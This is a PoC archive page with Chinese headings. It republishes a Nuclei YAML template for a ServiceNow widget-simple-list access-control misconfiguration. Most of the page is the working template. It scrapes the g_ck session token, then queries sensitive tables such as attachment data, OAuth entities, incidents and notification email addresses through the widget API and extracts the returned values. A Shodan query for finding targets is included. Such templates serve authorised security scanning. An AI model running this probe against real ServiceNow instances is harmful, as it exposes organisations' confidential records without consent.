---
title: 'servicenow-widget-misconfig: ServiceNow Widget-Simple-List - Misconfiguration'
cve: ''
severity: ''
type: ''
vendor: servicenow
product: ServiceNow Widget
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/servicenow-widget-misconfig.yaml
biupoc_url: https://poc.biu.life/ti/kFE3EOokBLGvBB_VGWSA80u0SSK7uYqT-3-Uorx6o5_5OrmwxAiZBoq4aKcmnEQ375rB-jhHx77F3J9hf6YCvPuwc_px1mU9FnxHrKf8OoEDquqAu_w
references:
- https://support.servicenow.com/kb?id=kb_article_view&sysparm_article=KB1553688
- https://github.com/bsysop/servicenow
- https://arcticwolf.com/resources/blog/data-exposure-misconfiguration-issue-in-servicenow/
- https://www.secureblink.com/cyber-security-news/service-now-acl-misconfigurations-found-in-widgets-exploited
- https://projectdiscovery.io/blog/nuclei-templates-monthly-october-2023-edition
- https://github.com/projectdiscovery/nuclei-templates/issues/8440
- https://www.enumerated.ie/index/servicenow-data-exposure
- https://vinayakagrawal95.medium.com/servicenow-data-exposure-a-misconfiguration-story-e7b00d7a6252
- https://appomni.com/ao-labs/a-technical-analysis-and-lessons-from-the-recent-service-now-misconfiguration-risks/
- https://www.linkedin.com/pulse/potential-public-list-widget-misconfiguration-what-should-chung-azeqc
---

# servicenow-widget-misconfig: ServiceNow Widget-Simple-List - Misconfiguration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kFE3EOokBLGvBB_VGWSA80u0SSK7uYqT-3-Uorx6o5_5OrmwxAiZBoq4aKcmnEQ375rB-jhHx77F3J9hf6YCvPuwc_px1mU9FnxHrKf8OoEDquqAu_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **影响产品**：ServiceNow Widget
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: servicenow-widget-misconfig

info:
  name: ServiceNow Widget-Simple-List - Misconfiguration
  author: DhiyaneshDk
  severity: unknown
  reference:
    - https://github.com/bsysop/servicenow
    - https://twitter.com/ConspiracyProof/status/1713270026046685272
    - https://www.enumerated.ie/servicenow-data-exposure
  classification:
    cpe: cpe:2.3:a:servicenow:servicenow:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 54
    vendor: servicenow
    product: servicenow
    shodan-query: title:"servicenow"
  tags: servicenow,widget,misconfig,vuln

http:
  - raw:
      - |
        @once
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        @once
        GET /login.do HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /api/now/sp/widget/widget-simple-list?{{table_list}} HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
        X-UserToken: {{user-token}}
        Content-Type: application/json

        {}

    payloads:
      table_list:
        - t=kb_knowledge&f=text
        - t=cmdb_model&f=name
        - t=cmn_department&f=app_name
        - t=licensable_app&f=app_name
        - t=alm_asset&f=display_name
        - t=sys_attachment&f=file_name
        - t=sys_attachment_doc&f=data
        - t=oauth_entity&f=name
        - t=cmn_cost_center&f=name
        - t=cmdb_model&f=name
        - t=sc_cat_item&f=name
        - t=sn_admin_center_application&f-name
        - t=cmn_company&f=name
        - t=sys_email_attachment&f=email
        - t=sys_email_attachment&f=attachment
        - t=cmn_notif_device&f=email_address
        - t=sys_portal_age&f=display_name
        - t=incident&f=short_description

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"isValid":true'
          - '"count":'
        condition: and

      - type: regex
        part: body
        regex:
          - '"display_value":"(.*)",'

    extractors:
      - type: regex
        name: user-token
        group: 1
        regex:
          - var g_ck = '([0-9a-z]+)'
        internal: true

      - type: regex
        part: body
        group: 1
        regex:
          - '"count":([0-9]+),'
# digest: 4a0a0047304502204cd0936d8cacb60ee6d2734c52f4a47dcd8b008be76f03dd004fae8d1823338702210094f90a7f31bb568ab2d0b79da1f9652c3406de720fcaea16aba50e6f8aa01064:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_servicenow-widget-misconfig-servicenow-widget-simple-list-misconfiguration.yaml`](../../pocs/2025/2025_servicenow-widget-misconfig-servicenow-widget-simple-list-misconfiguration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/servicenow-widget-misconfig.yaml
- https://support.servicenow.com/kb?id=kb_article_view&sysparm_article=KB1553688
- https://github.com/bsysop/servicenow
- https://arcticwolf.com/resources/blog/data-exposure-misconfiguration-issue-in-servicenow/
- https://www.secureblink.com/cyber-security-news/service-now-acl-misconfigurations-found-in-widgets-exploited
- https://projectdiscovery.io/blog/nuclei-templates-monthly-october-2023-edition
- https://github.com/projectdiscovery/nuclei-templates/issues/8440
- https://www.enumerated.ie/index/servicenow-data-exposure
- https://vinayakagrawal95.medium.com/servicenow-data-exposure-a-misconfiguration-story-e7b00d7a6252
- https://appomni.com/ao-labs/a-technical-analysis-and-lessons-from-the-recent-service-now-misconfiguration-risks/
- https://www.linkedin.com/pulse/potential-public-list-widget-misconfiguration-what-should-chung-azeqc
